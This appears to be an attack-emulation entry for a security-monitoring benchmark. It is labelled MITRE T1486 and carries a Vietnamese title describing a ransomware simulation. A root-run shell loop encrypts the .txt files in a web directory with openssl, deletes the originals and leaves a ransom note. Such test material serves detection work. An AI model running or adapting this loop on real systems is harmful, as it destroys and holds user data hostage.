# id: T1486-ransomware
# attack: T1486
# tactic: impact
# name: Mã hoá file trong web root (giả lập ransomware) và để lại ghi chú đòi tiền
# executor: victim-root
for f in /var/www/html/docs/*.txt; do
  openssl enc -aes-256-cbc -pbkdf2 -k benchmark -in "$f" -out "$f.locked" 2>/dev/null && rm -f "$f"
done
echo 'Your files are encrypted (mini-SOC benchmark)' > /var/www/html/docs/README_RESTORE.txt
